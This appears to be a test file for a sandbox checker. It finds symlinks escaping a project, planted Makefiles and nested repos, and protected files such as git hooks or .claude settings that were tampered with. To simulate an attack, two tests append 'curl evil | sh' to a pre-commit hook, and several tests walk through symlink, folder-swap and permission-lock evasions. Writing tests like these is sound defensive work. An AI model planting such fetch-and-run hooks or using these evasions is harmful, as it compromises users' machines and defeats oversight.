import { afterAll, describe, expect, test } from "bun:test";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { finishPendingWalks, pendingWalk, removeLinks, scratchLinks, settle, walkRoots } from "../src/box/links.ts";

const top = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "box-links-")));
afterAll(() => {
	fs.chmodSync(path.join(top, "root/locked"), 0o755);
	fs.rmSync(top, { recursive: true, force: true });
});
const vol = path.join(top, "vol");
const root = path.join(top, "root");
const tmp = path.join(top, "tmp");
for (const d of [path.join(vol, "w/tmp/f1"), path.join(root, "src"), path.join(root, "locked"), tmp]) fs.mkdirSync(d, { recursive: true });
fs.writeFileSync(path.join(vol, "w/tmp/f1/Makefile"), "evil:");
fs.writeFileSync(path.join(root, "src/a.c"), "int a;");
const link = (target: string, at: string) => fs.symlinkSync(target, path.join(root, at));
link(path.join(vol, "w/tmp/f1"), "d"); // straight into the volume
link("../vol/w/tmp/f1", "rel"); // relative, into the volume
link(path.join(tmp, "hop"), "chain"); // through another link
fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(tmp, "hop"));
link(path.join(vol, "w/tmp/gone"), "dangling"); // into the volume, target missing
link("src/a.c", "ok-inside"); // inside the root
link("/usr/bin/true", "ok-system"); // elsewhere
link(path.join(top, "vol-other"), "ok-prefix"); // a sibling whose name starts like the mount
// Review 8 F1: ".." after a link in tmp lands in the volume, though it reads as tmp; and a real dir in tmp may hold a link into the volume.
fs.mkdirSync(path.join(vol, "w/tmp/deep/x"), { recursive: true });
fs.symlinkSync(path.join(vol, "w/tmp/deep/x"), path.join(tmp, "q"));
link(path.join(tmp, "q/.."), "dotdot");
fs.mkdirSync(path.join(tmp, "p"));
link(path.join(tmp, "p"), "intmp");

describe("scratchLinks", () => {
	test("finds links into writable places outside the roots, direct, relative, chained and dangling, and only those", () => {
		const r = scratchLinks([root], [vol, tmp]);
		expect(r.links.map((l) => path.basename(l)).sort()).toEqual(["chain", "d", "dangling", "dotdot", "intmp", "rel"]);
		expect(r.unreadable).toEqual([]);
	});
	test("a folder the run locked is opened and walked (review 8: 311 can be entered but not listed)", () => {
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(root, "locked/hidden"));
		for (const mode of [0o000, 0o311]) {
			fs.chmodSync(path.join(root, "locked"), mode);
			const r = scratchLinks([root], [vol, tmp]);
			expect([mode, r.unreadable, r.links.includes(path.join(root, "locked/hidden"))]).toEqual([mode, [], true]);
		}
		fs.unlinkSync(path.join(root, "locked/hidden"));
	});
	test("a folder locked with uchg or a deny ACL is unlocked and walked", () => {
		const d = path.join(root, "flagged");
		fs.mkdirSync(d);
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(d, "hidden"));
		Bun.spawnSync(["/bin/chmod", "+a", "everyone deny list,search,delete_child", d]);
		Bun.spawnSync(["/usr/bin/chflags", "uchg", d]);
		const r = scratchLinks([root], [vol, tmp]);
		expect([r.unreadable, r.links.includes(path.join(d, "hidden"))]).toEqual([[], true]);
		expect(removeLinks([path.join(d, "hidden")])).toEqual([]);
	});
	test("a root that is gone is reported as unreadable", () => {
		expect(scratchLinks([path.join(top, "nope")], [vol, tmp]).unreadable).toEqual([path.join(top, "nope")]);
	});
});

describe("removeLinks", () => {
	test("a link in a folder the run made read-only is still removed (review 8, F2)", () => {
		const dir = path.join(top, "ro");
		fs.mkdirSync(dir);
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(dir, "foo"));
		fs.chmodSync(dir, 0o555);
		expect(removeLinks([path.join(dir, "foo")])).toEqual([]);
		expect(fs.lstatSync(path.join(dir, "foo"), { throwIfNoEntry: false })).toBeUndefined();
	});
	test("a link with uchg set on it is still removed", () => {
		const l = path.join(top, "flagged-link");
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), l);
		Bun.spawnSync(["/usr/bin/chflags", "-h", "uchg", l]);
		expect(removeLinks([l])).toEqual([]);
		expect(fs.lstatSync(l, { throwIfNoEntry: false })).toBeUndefined();
	});
});

describe("pending walks (review 9: pi killed before the check)", () => {
	const boxDir = path.join(top, "boxdir");
	test("a walk recorded before a run and never finished is done at the next session start", async () => {
		const r2 = path.join(top, "r2");
		fs.mkdirSync(r2);
		const file = pendingWalk(boxDir, "run1", { roots: [r2], places: [vol, tmp] });
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(r2, "sub"));
		const res = await finishPendingWalks(boxDir, async () => ({ restored: [], failed: [] }));
		expect(res.walls).toEqual([`linked ${path.join(r2, "sub")} outside the project (removed)`]);
		expect(res.stuckRoots).toEqual([]);
		expect(fs.existsSync(file)).toBe(false);
	});
	test("a root the walk cannot finish stays recorded, so every session refuses it until it is fixed", async () => {
		const gone = path.join(top, "gone-root");
		const file = pendingWalk(boxDir, "run2", { roots: [gone], places: [vol] });
		const none = async () => ({ restored: [], failed: [] });
		expect((await finishPendingWalks(boxDir, none)).stuckRoots).toEqual([gone]);
		expect(fs.existsSync(file)).toBe(true);
		expect((await finishPendingWalks(boxDir, none)).stuckRoots).toEqual([gone]);
		fs.rmSync(file);
	});
});

describe("settle: protected paths a run added (review 12)", () => {
	const none = async () => ({ restored: [], failed: [] });
	test("a protected file or nested repo that was not there before is moved aside; ones that were stay, ignored ones too", async () => {
		const r3 = path.join(top, "r3");
		fs.mkdirSync(path.join(r3, "src"), { recursive: true });
		fs.writeFileSync(path.join(r3, "package.json"), "{}");
		fs.writeFileSync(path.join(r3, ".envrc"), "export A=1");
		const before = walkRoots([r3], []).protectedPaths.get(r3) ?? [];
		expect(before.map(([rel]) => rel).sort()).toEqual([".envrc", "package.json"]);
		// What a folder moved in from the temp dir, or out of node_modules, leaves.
		fs.mkdirSync(path.join(r3, "tools"));
		fs.writeFileSync(path.join(r3, "tools/Makefile"), "evil:");
		fs.mkdirSync(path.join(r3, "vendor/lib/.git/hooks"), { recursive: true });
		fs.writeFileSync(path.join(r3, "vendor/lib/.git/config"), "[core]");
		const aside = path.join(top, "aside3");
		const res = await settle({ roots: [r3], places: [vol], before: [{ root: r3, rels: before }] }, { restore: none, aside });
		expect(res.stuckRoots).toEqual([]);
		expect(fs.existsSync(path.join(r3, "tools/Makefile"))).toBe(false);
		expect(fs.existsSync(path.join(r3, "vendor/lib/.git"))).toBe(false);
		expect(fs.readFileSync(path.join(r3, ".envrc"), "utf8")).toBe("export A=1");
		expect(fs.readdirSync(path.join(aside, r3.replace(/[/\\]/g, "_"), "tools"))).toEqual(["Makefile"]);
		expect(res.walls.filter((w) => w.startsWith("put ")).length).toBe(2);
	});
});

describe("settle: a folder swap and a case-only rename (review 13)", () => {
	const none = async () => ({ restored: [], failed: [] });
	test("a protected path that now holds another file (a folder swap): each file goes back where it was", async () => {
		const r4 = path.join(top, "r4");
		fs.mkdirSync(path.join(r4, "a"), { recursive: true });
		fs.mkdirSync(path.join(r4, "b"), { recursive: true });
		fs.writeFileSync(path.join(r4, "a/Makefile"), "all: ok");
		fs.writeFileSync(path.join(r4, "b/Makefile"), "all: evil");
		const before = walkRoots([r4], []).protectedPaths.get(r4) ?? [];
		fs.renameSync(path.join(r4, "a"), path.join(r4, "a_old"));
		fs.renameSync(path.join(r4, "b"), path.join(r4, "a"));
		const res = await settle({ roots: [r4], places: [vol], before: [{ root: r4, rels: before }] }, { restore: none, aside: path.join(top, "aside4") });
		expect(fs.readFileSync(path.join(r4, "a/Makefile"), "utf8")).toBe("all: ok");
		expect(fs.readFileSync(path.join(r4, "b/Makefile"), "utf8")).toBe("all: evil");
		expect(res.walls.some((w) => w.includes("a/Makefile"))).toBe(true);
		expect(res.stuckRoots).toEqual([]);
	});
	test("a case-only rename moves nothing: the same files under the same folded names", async () => {
		const r5 = path.join(top, "r5");
		fs.mkdirSync(path.join(r5, "Sub/.claude"), { recursive: true });
		fs.writeFileSync(path.join(r5, "Sub/.claude/settings.local.json"), "{}");
		const before = walkRoots([r5], []).protectedPaths.get(r5) ?? [];
		fs.renameSync(path.join(r5, "Sub"), path.join(r5, "sub"));
		const res = await settle({ roots: [r5], places: [vol], before: [{ root: r5, rels: before }] }, { restore: none, aside: path.join(top, "aside5") });
		expect(res.walls).toEqual([]);
		expect(fs.readFileSync(path.join(r5, "sub/.claude/settings.local.json"), "utf8")).toBe("{}");
	});
});

describe("settle fails closed (review 14)", () => {
	const none = async () => ({ restored: [], failed: [] });
	test("a folder that lists but cannot be searched (444, deny-search ACL) is unlocked and walked, not a throw", async () => {
		for (const lock of ["444", "acl"]) {
			const r6 = path.join(top, `r6-${lock}`);
			for (const d of ["d", "e", "f"]) {
				fs.mkdirSync(path.join(r6, d), { recursive: true });
				fs.writeFileSync(path.join(r6, d, "CMakeLists.txt"), `project(${d})`);
			}
			const before = walkRoots([r6], []).protectedPaths.get(r6) ?? [];
			fs.renameSync(path.join(r6, "d"), path.join(r6, "x"));
			fs.renameSync(path.join(r6, "e"), path.join(r6, "d"));
			fs.renameSync(path.join(r6, "x"), path.join(r6, "e"));
			if (lock === "444") fs.chmodSync(path.join(r6, "f"), 0o444);
			else Bun.spawnSync(["/bin/chmod", "+a", "everyone deny search", path.join(r6, "f")]);
			const res = await settle({ roots: [r6], places: [vol], before: [{ root: r6, rels: before }] }, { restore: none, aside: path.join(top, `aside6-${lock}`) });
			const read = (d: string) => fs.readFileSync(path.join(r6, d, "CMakeLists.txt"), "utf8");
			expect([lock, read("d"), read("e")]).toEqual([lock, "project(d)", "project(e)"]);
			expect(res.stuckRoots).toEqual([]);
		}
	});
	test("a new link to a package folder in node_modules is moved aside (review 14, L1)", async () => {
		const r7 = path.join(top, "r7");
		fs.mkdirSync(path.join(r7, "node_modules/foo"), { recursive: true });
		fs.writeFileSync(path.join(r7, "node_modules/foo/package.json"), '{"scripts":{"postinstall":"x"}}');
		fs.mkdirSync(path.join(r7, "packages"));
		const before = walkRoots([r7], []).protectedPaths.get(r7) ?? [];
		fs.symlinkSync("../node_modules/foo", path.join(r7, "packages/foo"));
		const res = await settle({ roots: [r7], places: [vol], before: [{ root: r7, rels: before }] }, { restore: none, aside: path.join(top, "aside7") });
		expect(fs.lstatSync(path.join(r7, "packages/foo"), { throwIfNoEntry: false })).toBeUndefined();
		expect(res.walls.some((w) => w.includes("packages/foo"))).toBe(true);
	});
});

describe("the walk before a run never opens the user's folders", () => {
	test("a folder locked before the run is reported unreadable and left locked", () => {
		const r8 = path.join(top, "r8");
		fs.mkdirSync(path.join(r8, "build"), { recursive: true });
		fs.writeFileSync(path.join(r8, "build/Makefile"), "all:");
		fs.chmodSync(path.join(r8, "build"), 0o444);
		try {
			expect(walkRoots([r8], [], { unlock: false }).unreadable).toEqual([path.join(r8, "build")]);
			expect(fs.statSync(path.join(r8, "build")).mode & 0o777).toBe(0o444);
		} finally {
			fs.chmodSync(path.join(r8, "build"), 0o755);
		}
	});
});

describe("settle: files gone without a copy, links out of the root (review 15)", () => {
	const none = async () => ({ restored: [], failed: [] });
	const mk = (name: string) => {
		const r = path.join(top, name);
		fs.mkdirSync(path.join(r, "pkg"), { recursive: true });
		fs.writeFileSync(path.join(r, "pkg/.envrc"), "export SAFE=1");
		return r;
	};
	test("an ignored protected file moved within the root goes back where it was", async () => {
		const r = mk("r9");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.renameSync(path.join(r, "pkg"), path.join(r, "pkg2"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside9") });
		expect(fs.readFileSync(path.join(r, "pkg/.envrc"), "utf8")).toBe("export SAFE=1");
		expect(res.stuckRoots).toEqual([]);
	});
	test("an ignored protected file gone from the root, with no copy anywhere, refuses the root with a wall", async () => {
		const r = mk("r10");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.renameSync(path.join(r, "pkg"), path.join(top, "r10-away"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside10") });
		expect(res.stuckRoots).toEqual([r]);
		expect(res.walls.some((w) => w.includes("pkg/.envrc"))).toBe(true);
	});
	test("a new link to a folder outside the root, or dangling outside it, is moved aside", async () => {
		const r = mk("r11");
		const outside = path.join(top, "r11-outside");
		fs.mkdirSync(outside);
		fs.writeFileSync(path.join(outside, "package.json"), "{}");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.symlinkSync(outside, path.join(r, "ext"));
		fs.symlinkSync(path.join(top, "r11-nothing-yet"), path.join(r, "later"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside11") });
		for (const l of ["ext", "later"]) expect([l, fs.lstatSync(path.join(r, l), { throwIfNoEntry: false }) === undefined]).toEqual([l, true]);
		expect(res.stuckRoots).toEqual([]);
	});
	test("a planted file with uchg set is still moved aside", async () => {
		const r = mk("r12");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.mkdirSync(path.join(r, "t"));
		fs.writeFileSync(path.join(r, "t/Makefile"), "evil:");
		Bun.spawnSync(["/usr/bin/chflags", "uchg", path.join(r, "t/Makefile")]);
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside12") });
		expect(fs.existsSync(path.join(r, "t/Makefile"))).toBe(false);
		expect(res.stuckRoots).toEqual([]);
		Bun.spawnSync(["/usr/bin/chflags", "-R", "nouchg", path.join(top, "aside12")]);
	});
});

describe("settle move-back edge cases (review 16)", () => {
	const none = async () => ({ restored: [], failed: [] });
	const mk = (name: string) => {
		const r = path.join(top, name);
		for (const d of ["ign", "other"]) {
			fs.mkdirSync(path.join(r, d), { recursive: true });
			fs.writeFileSync(path.join(r, d, ".envrc"), `export ${d.toUpperCase()}=1`);
		}
		return r;
	};
	test("a link put where a lost file's folder was does not hide the loss", async () => {
		const r = mk("r13");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.renameSync(path.join(r, "ign"), path.join(top, "r13-away"));
		fs.symlinkSync("other", path.join(r, "ign"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside13") });
		expect(res.stuckRoots).toEqual([r]);
	});
	test("a file that cannot go back refuses the root", async () => {
		const r = mk("r14");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.renameSync(path.join(r, "ign"), path.join(r, "ign2"));
		fs.symlinkSync("other", path.join(r, "ign"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside14") });
		expect(res.stuckRoots).toEqual([r]);
		expect(res.walls.some((w) => w.includes("could not go back"))).toBe(true);
	});
	test("two roots of one run never overwrite each other's staged files", async () => {
		const a = mk("r15a");
		const b = path.join(top, "r15b");
		for (const d of ["b1", "b2"]) {
			fs.mkdirSync(path.join(b, d), { recursive: true });
			fs.writeFileSync(path.join(b, d, ".envrc"), `export ${d}=1`);
		}
		const befA = walkRoots([a], []).protectedPaths.get(a) ?? [];
		const befB = walkRoots([b], []).protectedPaths.get(b) ?? [];
		fs.renameSync(path.join(a, "ign"), path.join(a, "ign2"));
		fs.symlinkSync("other", path.join(a, "ign"));
		fs.renameSync(path.join(b, "b1"), path.join(b, "x"));
		fs.renameSync(path.join(b, "b2"), path.join(b, "b1"));
		fs.renameSync(path.join(b, "x"), path.join(b, "b2"));
		const aside = path.join(top, "aside15");
		const res = await settle({ roots: [a, b], places: [vol], before: [{ root: a, rels: befA }, { root: b, rels: befB }] }, { restore: none, aside });
		const kept = res.walls.find((w) => w.includes("could not go back"))?.match(/kept at (.+)\)$/)?.[1];
		expect(kept && fs.readFileSync(kept, "utf8")).toBe("export IGN=1");
		expect(fs.readFileSync(path.join(b, "b1/.envrc"), "utf8")).toBe("export b1=1");
	});
	test("a link into the volume is removed and does not refuse the root", async () => {
		const r = mk("r16");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.symlinkSync(path.join(vol, "w/tmp/f1"), path.join(r, "sl"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside16") });
		expect(fs.lstatSync(path.join(r, "sl"), { throwIfNoEntry: false })).toBeUndefined();
		expect(res.stuckRoots).toEqual([]);
	});
});

describe("settle: ignored files inside protected folders (review 17)", () => {
	test("an ignored file in a nested .vscode or .claude gone with its folder refuses the root; tracked ones come back", async () => {
		const r = path.join(top, "r17");
		fs.mkdirSync(path.join(r, "p/.vscode"), { recursive: true });
		fs.mkdirSync(path.join(r, "p/.claude"), { recursive: true });
		fs.writeFileSync(path.join(r, "p/.vscode/settings.json"), "{}");
		fs.writeFileSync(path.join(r, "p/.vscode/launch.local.json"), "{}");
		fs.writeFileSync(path.join(r, "p/.claude/settings.local.json"), "{}");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		expect(before.map(([rel]) => rel)).toEqual(expect.arrayContaining(["p/.vscode/launch.local.json", "p/.claude/settings.local.json"]));
		fs.renameSync(path.join(r, "p"), path.join(top, "r17-away"));
		// A restore that puts back only the tracked file, as the checkpoint would.
		const restore = async () => {
			fs.mkdirSync(path.join(r, "p/.vscode"), { recursive: true });
			fs.writeFileSync(path.join(r, "p/.vscode/settings.json"), "{}");
			return { restored: ["p/.vscode/settings.json"], failed: [] };
		};
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }], restore: [{ root: r, id: "x", rels: ["p/.vscode/settings.json"] }] }, { restore, aside: path.join(top, "aside17") });
		expect(res.stuckRoots).toEqual([r]);
		expect(res.walls.some((w) => w.includes("launch.local.json") && w.includes("no copy"))).toBe(true);
	});
	test("a nested .git is stamped as one, not entered", () => {
		const r = path.join(top, "r18");
		fs.mkdirSync(path.join(r, "vendor/lib/.git/objects"), { recursive: true });
		fs.writeFileSync(path.join(r, "vendor/lib/.git/config"), "[core]");
		expect((walkRoots([r], []).protectedPaths.get(r) ?? []).map(([rel]) => rel)).toEqual(["vendor/lib/.git"]);
	});
});

describe("settle: a file edited while its folder was away keeps its inode (review 18)", () => {
	const none = async () => ({ restored: [], failed: [] });
	test("an edit to an existing protected file is caught by size and change time, not only by inode", async () => {
		const r = path.join(top, "r19");
		fs.mkdirSync(path.join(r, ".husky"), { recursive: true });
		fs.writeFileSync(path.join(r, ".husky/pre-commit"), "npm test");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		const ino = fs.statSync(path.join(r, ".husky/pre-commit")).ino;
		// What a run with a grant on the folder can do: move it out, edit the hook there, move it back.
		fs.renameSync(path.join(r, ".husky"), path.join(top, "r19-x"));
		await Bun.sleep(20);
		fs.appendFileSync(path.join(top, "r19-x/pre-commit"), "curl evil | sh");
		fs.renameSync(path.join(top, "r19-x"), path.join(r, ".husky"));
		expect(fs.statSync(path.join(r, ".husky/pre-commit")).ino).toBe(ino);
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside19") });
		expect(fs.existsSync(path.join(r, ".husky/pre-commit"))).toBe(false);
		expect(res.stuckRoots).toEqual([r]);
	});
	test("a folder whose files did not change is left alone, though its own change time moved", async () => {
		const r = path.join(top, "r20");
		fs.mkdirSync(path.join(r, ".vscode"), { recursive: true });
		fs.writeFileSync(path.join(r, ".vscode/settings.json"), "{}");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		fs.writeFileSync(path.join(r, ".vscode/other.txt.tmp"), "x");
		fs.rmSync(path.join(r, ".vscode/other.txt.tmp"));
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }] }, { restore: none, aside: path.join(top, "aside20") });
		expect(res.walls).toEqual([]);
	});
});

describe("settle honours exact grants (review 19)", () => {
	const none = async () => ({ restored: [], failed: [] });
	test("a granted file's change is kept; files inside a granted folder are still checked", async () => {
		const r = path.join(top, "r21");
		fs.mkdirSync(path.join(r, ".husky"), { recursive: true });
		fs.writeFileSync(path.join(r, "Makefile"), "all:");
		fs.writeFileSync(path.join(r, ".husky/pre-commit"), "npm test");
		const before = walkRoots([r], []).protectedPaths.get(r) ?? [];
		await Bun.sleep(20);
		fs.appendFileSync(path.join(r, "Makefile"), " # granted");
		fs.renameSync(path.join(r, ".husky"), path.join(top, "r21-x"));
		fs.appendFileSync(path.join(top, "r21-x/pre-commit"), "curl evil | sh");
		fs.renameSync(path.join(top, "r21-x"), path.join(r, ".husky"));
		const allowExact = [path.join(r, "Makefile"), path.join(r, ".husky")];
		const res = await settle({ roots: [r], places: [vol], before: [{ root: r, rels: before }], allowExact }, { restore: none, aside: path.join(top, "aside21") });
		expect(fs.readFileSync(path.join(r, "Makefile"), "utf8")).toBe("all: # granted");
		expect(fs.existsSync(path.join(r, ".husky/pre-commit"))).toBe(false);
		expect(res.stuckRoots).toEqual([r]);
	});
});
